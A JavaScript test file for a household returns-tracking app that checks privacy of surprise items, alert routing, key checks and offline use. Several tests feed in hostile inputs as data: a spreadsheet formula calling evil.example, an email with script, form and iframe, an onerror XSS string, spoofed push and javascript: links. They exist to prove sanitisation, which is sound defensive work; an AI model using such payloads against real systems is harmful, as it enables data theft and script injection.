/* =============================================================================
   What must never happen: a surprise that shows, an alert to the wrong person, a
   stranger who gets in, or an email that does something to the list, the Sheet or
   the phone. The back end is the real one (apps-script/), run by stand-in-sheet.cjs.

     node tests/kept-safe.cjs

   Needs Playwright with Chromium. Nothing real is read or changed.
   ============================================================================= */
"use strict";
const http = require("node:http");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const vm = require("node:vm");
const { execFileSync } = require("node:child_process");
const { chromium } = require("playwright");
const { createStandInSheet } = require("./stand-in-sheet.cjs");

const appFolder = path.resolve(__dirname, "..");
const OLDER_VERSION = "8b2e0f1";   // the app and script that were live before this one, for going back to
const dateFromToday = days => {
  const date = new Date();
  date.setDate(date.getDate() + days);
  return date.getFullYear() + "-" + String(date.getMonth() + 1).padStart(2, "0") + "-" + String(date.getDate()).padStart(2, "0");
};
function mustBe(description, found, wanted) {
  if (JSON.stringify(found) !== JSON.stringify(wanted)) throw new Error(description + ": found " + JSON.stringify(found) + ", wanted " + JSON.stringify(wanted));
}
const base = { status: "toReturn", storeName: "Amazon", dropOffPlace: "UPS Store", bringItems: ["The item"], deadlineDate: dateFromToday(10), ownedBy: "Sam", addedBy: "Sam", createdAt: 1 };
const SAMS_PHONE = "https://fcm.googleapis.com/fcm/send/sam", ALEXS_PHONE = "https://fcm.googleapis.com/fcm/send/alex";
const PHONES = [["Sam", SAMS_PHONE, "", "", ""], ["Alex", ALEXS_PHONE, "", "", ""]];
const ask = (sheet, action, request = {}) => sheet.answer(JSON.stringify({ key: "sample", action, ...request }));
/** A change as the app sends it. */
const change = (id, by, changes, group = Object.keys(changes)[0]) => ({ changeId: Math.random().toString(36), id, by, madeAt: Date.now(), changes, times: { [group]: { at: Date.now(), by, saw: Date.now() } }, notesBefore: "", statusBefore: "toReturn" });
const email = (id, itemName, more = {}) => ({ id: "gmail-" + id, itemName, storeName: "Amazon", status: "toReturn", deadlineDate: dateFromToday(20), ownedBy: "Sam", ...more });

const situations = {
  "A second email about a surprise keeps it hidden, one about something else doesn't get hidden"() {
    const sheet = createStandInSheet({ phones: PHONES, returns: [{ ...base, id: "game", itemName: "Wooden Board Game", orderNumber: "111-1", status: "refunded", refundedOn: dateFromToday(-9), isSurprise: true }] });
    ask(sheet, "importFromEmail", { returnRecord: email("2", "Wooden Board Game", { orderNumber: "111-1" }) });
    ask(sheet, "importFromEmail", { returnRecord: email("3", "Garden Hose", { orderNumber: "111-3" }) });
    const seenByAlex = ask(sheet, "list", { person: "Alex" }).returns.map(record => record.itemName);
    mustBe("Alex sees", seenByAlex, ["Garden Hose"]);
    mustBe("rows", sheet.all().length, 3);
    if (JSON.stringify(sheet.calendar).includes("Board Game")) throw new Error("it is on the calendar");
  },
  "A deleted surprise stays a surprise when the store writes about it again, however the email names it"() {
    const sheet = createStandInSheet({ returns: [{ ...base, id: "return-1", itemName: "Wooden Board Game", orderNumber: "111-1", sourceEmailThreadId: "talk", isSurprise: true }] });
    ask(sheet, "save", { person: "Sam", changes: [{ id: "return-1", by: "Sam", isDelete: true }] });
    const isHidden = record => { sheet.run("incoming = " + JSON.stringify(record)); return sheet.run("wasDeletedSurprise(incoming)"); };
    mustBe("same order and item", isHidden(email("a", "Board Game, Wooden Edition", { orderNumber: "111-1" })), true);
    mustBe("same conversation, no name", isHidden(email("b", "Return from Amazon (check the email)", { sourceEmailThreadId: "talk" })), true);
    mustBe("same store and name", isHidden(email("c", "Wooden board game")), true);
    mustBe("another item of the order", isHidden(email("d", "Garden Hose", { orderNumber: "111-1", sourceEmailThreadId: "talk" })), false);
    mustBe("another store", isHidden(email("e", "Wooden Board Game", { storeName: "Target" })), false);
    ask(sheet, "importFromEmail", { returnRecord: email("g", "Wooden Board Game", { orderNumber: "111-1" }) });
    mustBe("comes in hidden", [sheet.find("gmail-g").isSurprise, ask(sheet, "list", { person: "Alex" }).returns.length], [true, 0]);
    mustBe("nothing known", isHidden(email("f", "Return from Amazon (check the email)")), false);
    if (/board|game/i.test(JSON.stringify(sheet.run("readRowsOf(alertsSentSheet(), ALERTS_SENT_FIELDS)").filter(row => row.returnId === "return-1")))) throw new Error("the Sheet still names it");
  },
  "Alerts go to the owner's phone, once, and never to the one who added it"() {
    const sheet = createStandInSheet({ phones: PHONES });
    const add = (id, more) => { sheet.pokes.length = 0; ask(sheet, "save", { person: "Sam", changes: [{ id, by: "Sam", madeAt: Date.now(), isNew: true, changes: { ...base, id, itemName: id, ...more } }] }); return [...sheet.pokes]; };
    mustBe("Sam's own", add("mug", {}), []);
    mustBe("for Alex", add("scarf", { ownedBy: "Alex" }), [ALEXS_PHONE]);
    mustBe("from Sam's email", (() => { sheet.pokes.length = 0; ask(sheet, "importFromEmail", { returnRecord: email("9", "Garden Hose") }); return [...sheet.pokes]; })(), [SAMS_PHONE]);
    sheet.pokes.length = 0;
    sheet.run("sendAlertsForNewReturns()");
    mustBe("not again", sheet.pokes, []);
    mustBe("Alex's phone asks what is new", ask(sheet, "recentAlerts", { person: "Alex" }).alerts.map(alert => alert.itemName), ["scarf"]);
  },
  "The store charges or turns it down: the owner's phone hears it, also for a return they added"() {
    const sheet = createStandInSheet({ phones: PHONES, returns: [{ ...base, id: "mug", itemName: "Blue mug", orderNumber: "902000111222", storeName: "Target", status: "returned", returnedOn: dateFromToday(-6), updatedAt: Date.now() - 6 * 86400000, updatedBy: "Sam" }] });
    const write = (id, subject, line) => { sheet.pokes.length = 0; sheet.gmail.push({ id, sentAt: Date.now() - 60000, from: "Target <orders@target.example>", subject, html: "<p>Order # 902000111222</p><p>" + line + "</p>" }); sheet.run("checkGmailForReturns()"); const [alert] = ask(sheet, "recentAlerts", { person: "Sam" }).alerts; return [sheet.pokes.join(), alert && [alert.isWarning, alert.isCharged, alert.isTurnedDown]]; };
    mustBe("turned down", write("d1", "Your return was denied", "We inspected your return and can't accept it."), [SAMS_PHONE, [true, false, true]]);
    mustBe("charged", write("c1", "You've been charged for an unreturned item", "We never received your item, so we charged your Visa $43.10."), [SAMS_PHONE, [true, true, false]]);
  },
  "A return that becomes a surprise after its alert isn't named to the other person any more"() {
    const sheet = createStandInSheet({ phones: PHONES });
    ask(sheet, "save", { person: "Sam", changes: [{ id: "scarf", by: "Sam", madeAt: Date.now(), isNew: true, changes: { ...base, id: "scarf", itemName: "scarf", ownedBy: "" } }] });
    mustBe("alerted", ask(sheet, "recentAlerts", { person: "Alex" }).alerts.length, 1);
    ask(sheet, "save", { person: "Sam", changes: [change("scarf", "Sam", { ownedBy: "Sam", isSurprise: true })] });
    mustBe("after", ask(sheet, "recentAlerts", { person: "Alex" }).alerts, []);
    mustBe("the calendar", Object.values(sheet.calendar), []);
  },
  "A reminder follows the last day, and goes when it becomes a surprise"() {
    const sheet = createStandInSheet({ returns: [{ ...base, id: "mug", itemName: "Blue mug" }] });
    sheet.run("catchUpCalendarReminders()");
    const days = () => Object.values(sheet.calendar).map(event => event.date);
    mustBe("two days early", days(), [dateFromToday(8)]);
    // An all-day event starts at midnight, so 15 hours before the end of the day before is 9 AM.
    mustBe("a pop-up at 9 AM", Object.values(sheet.calendar).map(event => event.popUpMinutesBefore), [900]);
    ask(sheet, "save", { person: "Sam", changes: [change("mug", "Sam", { deadlineDate: dateFromToday(20), deadlineIsEstimate: false })] });
    mustBe("moved", days(), [dateFromToday(18)]);
    const words = () => Object.values(sheet.calendar).map(event => event.title);
    ask(sheet, "save", { person: "Sam", changes: [change("mug", "Sam", { isPreReturn: true })] });
    mustBe("a pre-return says there is a choice", words(), ["Return: Blue mug (Amazon), or keep it?"]);
    mustBe("kept as yes or no", ask(sheet, "list", { person: "Sam" }).returns.map(record => record.isPreReturn), [true]);
    ask(sheet, "save", { person: "Sam", changes: [change("mug", "Sam", { isPreReturn: false })] });
    mustBe("decided", words(), ["Return: Blue mug (Amazon)"]);
    ask(sheet, "save", { person: "Sam", changes: [change("mug", "Sam", { ownedBy: "Sam", isSurprise: true })] });
    mustBe("gone", days(), []);
  },
  ...Object.fromEntries([["the item", "itemPhotoFileId"], ["the box", "boxPhotoFileId"]].map(([what, field]) => ["A photo of " + what + ": Drive can't show it, it goes when it is replaced or taken off, and the other person never gets a surprise's", () => {
    const sheet = createStandInSheet({ rows: [["id", "status", "itemName", "ownedBy", "isSurprise", "changeTimes"], ["mug", "toReturn", "Blue mug", "Sam", "FALSE", ""]] });
    const photo = "data:image/jpeg;base64,/9j/4AAQSkZJRg==";
    const upload = () => ask(sheet, "uploadImage", { dataUrl: photo, isItemPhoto: true, fileName: "Blue mug" }).fileId;
    const save = (person, changes) => ask(sheet, "save", { person, changes: [change("mug", person, changes)] });
    const asks = person => ask(sheet, "image", { fileId: sheet.find("mug")[field], person });
    const first = upload();
    mustBe("not a picture to Drive", [sheet.files[first].type, sheet.fileNames[first]], ["text/plain", "return-photo.txt"]);
    save("Sam", { [field]: first });
    mustBe("a Sheet from before photos gets the column", sheet.find("mug")[field], first);
    mustBe("both can see it", [asks("Sam").dataUrl, asks("Alex").dataUrl], [photo, photo]);
    save("Sam", { itemName: "Blue mug, chipped" });
    mustBe("another change leaves it", Object.keys(sheet.files), [first]);
    const second = upload();
    save("Alex", { [field]: second });
    mustBe("the old one is gone", Object.keys(sheet.files), [second]);
    const late = change("mug", "Sam", { [field]: upload() });
    late.times[field].at -= 60000;
    ask(sheet, "save", { person: "Sam", changes: [late] });
    mustBe("one that came too late isn't left behind", [sheet.find("mug")[field], Object.keys(sheet.files)], [second, [second]]);
    save("Sam", { ownedBy: "Sam", isSurprise: true });
    mustBe("a surprise", [asks("Sam").dataUrl, asks("Alex").ok, asks(undefined).ok], [photo, false, false]);
    ask(sheet, "save", { person: "Sam", changes: [{ id: "mug", isDelete: true, by: "Sam", madeAt: Date.now() }] });
    mustBe("deleted with the return", Object.keys(sheet.files), []);
    save("Sam", { [field]: upload() });
    mustBe("a photo for a return that is gone", Object.keys(sheet.files), []);
    mustBe("not a picture", ask(sheet, "uploadImage", { dataUrl: "data:text/html;base64,PHA+", isItemPhoto: true }).ok, false);
  }])),
  "The photos of the item and of its box don't touch each other"() {
    const sheet = createStandInSheet({ returns: [{ ...base, id: "mug", itemName: "Blue mug" }] });
    const upload = () => ask(sheet, "uploadImage", { dataUrl: "data:image/jpeg;base64,/9j/4AAQSkZJRg==", isItemPhoto: true }).fileId;
    const save = (person, changes) => ask(sheet, "save", { person, changes: [change("mug", person, changes)] });
    const [item, box, newBox] = [upload(), upload(), upload()];
    save("Sam", { itemPhotoFileId: item });
    save("Alex", { isBoxed: true, boxDetails: "White box", boxPhotoFileId: box });
    save("Sam", { boxPhotoFileId: newBox });
    save("Sam", { isBoxed: false });
    mustBe("both", [sheet.find("mug").itemPhotoFileId, sheet.find("mug").boxPhotoFileId, Object.keys(sheet.files)], [item, newBox, [item, newBox]]);
    save("Sam", { itemPhotoFileId: "" });
    mustBe("only the box is left", Object.keys(sheet.files), [newBox]);
  },
  "Without the right key nothing is answered"() {
    const sheet = createStandInSheet({ returns: [{ ...base, id: "mug", itemName: "Blue mug" }] });
    ["list", "save", "delete", "image", "emailCopy", "importFromEmail", "recentAlerts", "savePhoneForAlerts"].forEach(action => [undefined, "", "wrong"].forEach(key =>
      mustBe(action, sheet.answer(JSON.stringify({ key, action, id: "mug", person: "Sam" })), { ok: false, error: "wrong_key" })));
    mustBe("still there", sheet.all().length, 1);
    sheet.properties.HOUSEHOLD_KEY = "";
    mustBe("a script without a key", sheet.answer(JSON.stringify({ key: "", action: "list" })).error, "wrong_key");
  },
  "Only this app's own pictures and emails can be fetched, and only phones can be alerted"() {
    const sheet = createStandInSheet({ files: { copy: { type: "text/html", bytes: Buffer.from("<p>Hello</p>") }, picture: { type: "image/png", bytes: Buffer.from("x") } } });
    mustBe("a picture", ask(sheet, "image", { fileId: "picture" }).ok, true);
    mustBe("an email", ask(sheet, "emailCopy", { fileId: "copy" }).ok, true);
    mustBe("another file as a picture", ask(sheet, "image", { fileId: "copy" }).ok, false);
    mustBe("another file as an email", ask(sheet, "emailCopy", { fileId: "picture" }).ok, false);
    mustBe("another site as a phone", ["https://evil.example/fcm.googleapis.com/", "http://fcm.googleapis.com/x", "https://fcm.googleapis.com.evil.example/x"].map(pushAddress => ask(sheet, "savePhoneForAlerts", { person: "Sam", pushAddress }).ok), [false, false, false]);
  },
  "Text in an email or a name never runs as a formula"() {
    const sheet = createStandInSheet({});
    ask(sheet, "importFromEmail", { returnRecord: email("1", '=IMPORTXML("https://evil.example","//a")') });
    ask(sheet, "save", { person: "Sam", changes: [change("gmail-1", "Sam", { notes: " ==1+1" })] });
    const [record] = sheet.all();
    mustBe("cells", [record.itemName.charAt(0), record.notes.charAt(0)], ["I", "1"]);
  },
  "A saved email can't run anything"() {
    const sheet = createStandInSheet({});
    sheet.gmail.push({ id: "m1", sentAt: Date.now() - 3600000, from: "Shop <returns@shop.example>", subject: "Your return is started", html: "<html><body><script>steal()</script><p>Your return has been started.</p><p>Order # 902000111333</p><p>Desk Fan</p><form action='https://evil.example'><input></form><iframe src='https://evil.example'></iframe><p>Return by " + dateFromToday(20) + "</p></body></html>" });
    sheet.run("checkGmailForReturns()");
    const [record] = sheet.all();
    const { html } = ask(sheet, "emailCopy", { fileId: record.emailCopyFileId });
    if (!/Desk Fan/.test(html) || /<script|<form|<iframe|steal/i.test(html)) throw new Error("the copy holds: " + html.slice(0, 300));
  },
  "A look back reads every email again, also the ones that were read before"() {
    const sheet = createStandInSheet({});
    sheet.gmail.push({ id: "m1", sentAt: Date.now() - 3600000, from: "Shop <returns@shop.example>", subject: "Your return is started", html: "<p>Your return has been started.</p><p>Order # 902000111333</p><p>Desk Fan</p>" });
    sheet.run("checkGmailForReturns()");
    sheet.run("checkGmailForReturns()");
    mustBe("the 5-minute check", sheet.gmailReads.length, 1);
    sheet.run("checkOlderEmails()");
    sheet.run("checkOlderEmails()");
    mustBe("both look backs", sheet.gmailReads.length, 3);
    mustBe("still one return", sheet.all().length, 1);
  },
  "Going back: the older script goes on with a Sheet the new one used"() {
    const folder = fs.mkdtempSync(path.join(os.tmpdir(), "older-returns-"));
    execFileSync("sh", ["-c", 'git -C "$0" archive ' + OLDER_VERSION + ' | tar -x -C "$1"', appFolder, folder]);
    const now = createStandInSheet({ returns: [{ ...base, id: "mug", itemName: "Blue mug" }, { ...base, id: "game", itemName: "Board game", isSurprise: true }] });
    ask(now, "save", { person: "Sam", changes: [change("mug", "Sam", { notes: "Chipped" }), { id: "scarf", by: "Sam", madeAt: Date.now(), isNew: true, changes: { ...base, id: "scarf", itemName: "Red scarf" } }] });
    const older = createStandInSheet({ rows: now.run("returnsSheet().getDataRange().getValues()").map(row => [...row]), appFolder: folder });
    mustBe("the list", ask(older, "list", { person: "Alex" }).returns.map(record => [record.itemName, record.notes]), [["Blue mug", "Chipped"], ["Red scarf", ""]]);
    ask(older, "save", { returnRecord: { ...older.find("mug"), status: "returned" } });
    ask(older, "importFromEmail", { returnRecord: email("1", "Garden Hose") });
    mustBe("still works", older.all().map(record => [record.id, record.status]), [["mug", "returned"], ["game", "toReturn"], ["scarf", "toReturn"], ["gmail-1", "toReturn"]]);
    fs.rmSync(folder, { recursive: true });
  },
  async "A shared screenshot is kept for the app, and an alert shows what the Sheet says"() {
    const kept = new Map(), handlers = {}, shown = [];
    const cache = { match: async address => (kept.has(String(address)) ? kept.get(String(address)).clone() : undefined), put: async (address, response) => { kept.set(String(address), response); }, addAll: async () => {} };
    const registration = { scope: "https://sample.test/", pushManager: { getSubscription: async () => null }, showNotification: async (title, options) => { shown.push([title, options.body, options.data.returnId]); } };
    const clients = {};
    let sheetAnswers = async () => Response.json({ ok: true, alerts: [{ returnId: "mug", sentAt: 5, itemName: "Blue mug", storeName: "Target", dropOffPlace: "Target", deadlineDate: "2026-12-12" }] });
    vm.runInNewContext(fs.readFileSync(path.join(appFolder, "service-worker.js"), "utf8"), {
      URL, Request, Response, Promise, setTimeout, JSON, caches: { open: async () => cache, match: async () => undefined, keys: async () => [] },
      fetch: () => sheetAnswers(),
      self: { clients, location: { origin: "https://sample.test" }, registration, addEventListener: (name, handler) => { handlers[name] = handler; } }
    });
    const form = new FormData();
    form.set("image", new Blob(["a picture"], { type: "image/png" }), "code.png");
    let answer;
    handlers.fetch({ request: new Request("https://sample.test/share-target", { method: "POST", body: form }), respondWith(promise) { answer = promise; } });
    mustBe("opens Add", (await answer).headers.get("location"), "https://sample.test/#add-shared");
    mustBe("the picture", await kept.get("shared-image").text(), "a picture");
    kept.set("alert-settings", Response.json({ scriptUrl: "https://script.google.com/sample", householdKey: "sample", person: "Sam" }));
    let done;
    handlers.push({ waitUntil(promise) { done = promise; } });
    await done;
    mustBe("the alert", shown, [["New return: Blue mug", "Target, drop off at Target, by Sat, Dec 12.", "mug"]]);
    handlers.push({ waitUntil(promise) { done = promise; } });
    await done;
    mustBe("not the same one twice", shown.slice(1).map(([title]) => title), ["Family Returns"]);
    const poke = async answer => { shown.length = 0; sheetAnswers = answer; handlers.push({ waitUntil(promise) { done = promise; } }); await done; return shown.map(([title]) => title); };
    const about = (sentAt, more) => async () => Response.json({ ok: true, alerts: [{ returnId: "mug", sentAt, itemName: "Blue mug", ...more }] });
    mustBe("a warning", await poke(about(6, { isWarning: true })), ["The store hasn't got this back: Blue mug"]);
    mustBe("a charge", await poke(about(7, { isWarning: true, isCharged: true })), ["The store charged you for Blue mug"]);
    mustBe("turned down", await poke(about(8, { isWarning: true, isTurnedDown: true })), ["The store turned down Blue mug"]);
    mustBe("no answer from the Sheet", await poke(async () => { throw new Error("no signal"); }), ["Family Returns"]);
    const opened = [];
    const tapAlert = async windows => { clients.matchAll = async () => windows; handlers.notificationclick({ notification: { close() {}, data: { returnId: "mug" } }, waitUntil(promise) { done = promise; } }); await done; };
    clients.openWindow = async address => { opened.push(address); };
    await tapAlert([]);
    await tapAlert([{ url: "https://sample.test/", postMessage: message => opened.push(message.openReturn), focus: async () => {} }]);
    mustBe("a tap opens the return", opened, ["https://sample.test/#return=mug", "mug"]);
  },
  "A changed app has a new number, or phones would keep the old one"() {
    const read = file => fs.readFileSync(path.join(appFolder, file), "utf8");
    const version = /APP_VERSION = "(\d+)"/.exec(read("service-worker.js"))[1];
    const files = [...read("index.html").matchAll(/(?:src|href)="([^"]+)\?v=(\d+)"/g)];
    mustBe("the number in index.html", [...new Set(files.map(match => match[2]))], [version]);
    files.forEach(([, file]) => { if (!read("service-worker.js").includes('"' + file + '"')) throw new Error(file + " isn't kept for opening without signal"); });
    // Compared with what is live: the main branch, or on that branch itself the commit before.
    const git = (...words) => execFileSync("git", ["-C", appFolder, ...words], { encoding: "utf8", maxBuffer: 5e7 }).trim();
    const shared = git("merge-base", "HEAD", "origin/main");
    const live = shared === git("rev-parse", "HEAD") && !git("status", "--porcelain") ? "HEAD~1" : shared;
    const before = file => execFileSync("git", ["-C", appFolder, "show", live + ":" + file], { encoding: "utf8", maxBuffer: 5e7 });
    const isChanged = ["index.html", ...files.map(match => match[1])].some(file => before(file) !== read(file));
    if (isChanged && !(Number(version) > Number(/(?:APP_VERSION = "|family-returns-app-v)(\d+)/.exec(before("service-worker.js"))[1]))) throw new Error("the number is still " + version);
  },
  async "Opened once, the app opens again with no signal at all"() {
    const types = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".png": "image/png", ".webmanifest": "application/manifest+json" };
    let isOn = true, isHanging = false;
    const server = http.createServer((request, response) => {
      if (isHanging) return;
      if (!isOn) { request.socket.destroy(); return; }
      const file = path.join(appFolder, new URL(request.url, "http://localhost").pathname.replace(/^\/$/, "/index.html"));
      if (!fs.existsSync(file)) { response.writeHead(404).end(); return; }
      response.writeHead(200, { "Content-Type": types[path.extname(file)] || "application/octet-stream", "Cache-Control": "no-store" });
      fs.createReadStream(file).pipe(response);
    });
    await new Promise(resolve => server.listen(0, "127.0.0.1", resolve));
    const browser = await chromium.launch();
    try {
      const context = await browser.newContext({ viewport: { width: 390, height: 844 } });
      const sheet = createStandInSheet({ returns: [{ ...base, id: "mug", itemName: "Blue mug", codeFormat: "qr_code", codeText: "SAMPLE" }] });
      await context.route(/^https:/, async route => { if (isOn && route.request().url().startsWith("https://script.google.com/")) await route.fulfill({ json: sheet.answer(route.request().postData()), headers: { "access-control-allow-origin": "*" } }); else await route.abort(); });
      await context.addInitScript(() => {
        if (window.self !== window.top) return;
        localStorage.setItem("family-returns-connection", JSON.stringify({ scriptUrl: "https://script.google.com/sample", householdKey: "sample" }));
        localStorage.setItem("family-returns-person-name", JSON.stringify("Sam"));
      });
      const page = await context.newPage();
      page.setDefaultTimeout(8000);
      const address = "http://127.0.0.1:" + server.address().port + "/";
      await page.goto(address);
      await page.locator("#pile >> text=Blue mug").waitFor();
      await page.evaluate(() => navigator.serviceWorker.ready);
      isOn = false;
      await page.close();
      const later = await context.newPage();
      later.setDefaultTimeout(8000);
      await later.goto(address);
      await later.locator("#pile-button button").click();
      await later.locator("#store-sheet svg, #store-sheet canvas, #store-sheet img").first().waitFor();
      mustBe("with its own look", await later.evaluate(() => getComputedStyle(document.querySelector(".app-button--next")).display !== "inline-block" && document.styleSheets.length >= 3), true);
      // One bar in the back of the store: the network neither answers nor fails.
      isHanging = true;
      await later.close();
      const last = await context.newPage();
      await last.goto(address, { timeout: 8000 });
      await last.locator("#pile >> text=Blue mug").waitFor({ timeout: 8000 });
    } finally { await browser.close(); server.closeAllConnections(); server.close(); }
  },
  async "On the phone: markup in a name stays text, emails can't run scripts, and a link can only be Google's"() {
    const types = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css" };
    const server = http.createServer((request, response) => {
      const file = path.join(appFolder, new URL(request.url, "http://localhost").pathname.replace(/^\/$/, "/index.html"));
      if (!fs.existsSync(file)) { response.writeHead(404).end(); return; }
      response.writeHead(200, { "Content-Type": types[path.extname(file)] || "application/octet-stream" });
      fs.createReadStream(file).pipe(response);
    });
    await new Promise(resolve => server.listen(0, "127.0.0.1", resolve));
    const nasty = '<img src=x onerror="window.wasRun=1"><b>Mug</b>';
    const sheet = createStandInSheet({ returns: ["toReturn", "toReturn", "returned", "refunded"].map((status, index) => ({ ...base, id: "nasty" + index, itemName: nasty, storeName: nasty, dropOffPlace: nasty + index, notes: nasty, orderNumber: nasty, storeNews: nasty, returnedOn: dateFromToday(-20), returnedBy: nasty, assignedTo: nasty, status, ownedBy: index === 1 ? nasty : "Sam", emailCopyFileId: "copy" })),
      files: { copy: { type: "text/html", bytes: Buffer.from("<p>Hello</p><script>top.wasRun=1; parent.wasRun=1</script>") } } });
    const asked = [];
    const browser = await chromium.launch();
    try {
      const context = await browser.newContext({ viewport: { width: 390, height: 844 }, serviceWorkers: "block" });
      await context.route(/^https:/, async route => {
        asked.push(new URL(route.request().url()).hostname);
        if (!route.request().url().startsWith("https://script.google.com/")) { await route.abort(); return; }
        await route.fulfill({ json: sheet.answer(route.request().postData()), headers: { "access-control-allow-origin": "*" } });
      });
      await context.addInitScript(() => {
        if (window.self !== window.top) return;
        localStorage.setItem("family-returns-connection", JSON.stringify({ scriptUrl: "https://script.google.com/sample", householdKey: "sample" }));
        localStorage.setItem("family-returns-person-name", JSON.stringify("Sam"));
      });
      const page = await context.newPage();
      page.setDefaultTimeout(8000);
      await page.goto("http://127.0.0.1:" + server.address().port + "/");
      await page.locator("#pile-button button").first().waitFor();
      const look = async where => { await page.waitForTimeout(400); mustBe(where, await page.evaluate(() => [window.wasRun || 0, document.querySelectorAll("img[src=x]").length]), [0, 0]); };
      await look("the first screen");
      await page.locator("[data-open-return]").first().click();
      await look("a return");
      await page.locator("#detail-more summary").click();
      await page.locator("text=Open the return email").click();
      await page.frameLocator("#email-frame").locator("text=Hello").waitFor();
      await look("the email");
      await page.goBack();
      await page.locator("#detail-actions >> text=Edit").click();
      await look("editing");
      await page.goBack();
      await page.goBack();
      await page.locator("#menu >> text=Refunds").click();
      await page.locator("#refund-list summary").click();
      await look("refunds");
      await page.locator("#menu >> text=To return").click();
      await page.locator("[data-show-codes]").first().click();
      await look("the counter");
      const link = scriptUrl => "#connect=" + Buffer.from(JSON.stringify({ scriptUrl, householdKey: "sample" })).toString("base64url");
      for (const address of ["https://evil.example/", "https://script.google.com.evil.example/", "http://script.google.com/", "javascript:alert(1)"]) {
        await page.evaluate(hash => { location.hash = hash; }, link(address));
        // The app steps back out of the address before the next one comes.
        await page.waitForFunction(() => !location.hash);
        await page.waitForTimeout(300);
      }
      await page.waitForTimeout(300);
      mustBe("no question about a link that isn't one", await page.locator("#connect-sheet").isVisible(), false);
      mustBe("asked other sites", asked.filter(host => !/^(script\.google|fonts\.(googleapis|gstatic))\.com$/.test(host)), []);
      mustBe("the connection", await page.evaluate(() => JSON.parse(localStorage.getItem("family-returns-connection")).scriptUrl), "https://script.google.com/sample");
    } finally { await browser.close(); server.close(); }
  }
};

(async () => {
  let failures = 0;
  for (const [name, carryOut] of Object.entries(situations)) {
    let problem = "";
    try { await carryOut(); } catch (error) { problem = process.env.SHOW_STACK ? error.stack : error.message.split("\n")[0]; }
    if (problem) failures += 1;
    console.log((problem ? "FAIL  " : "pass  ") + name + (problem ? ". " + problem : ""));
  }
  console.log(failures ? "\n" + failures + " failed" : "\nNothing leaks and nothing runs.");
  process.exit(failures ? 1 : 0);
})();
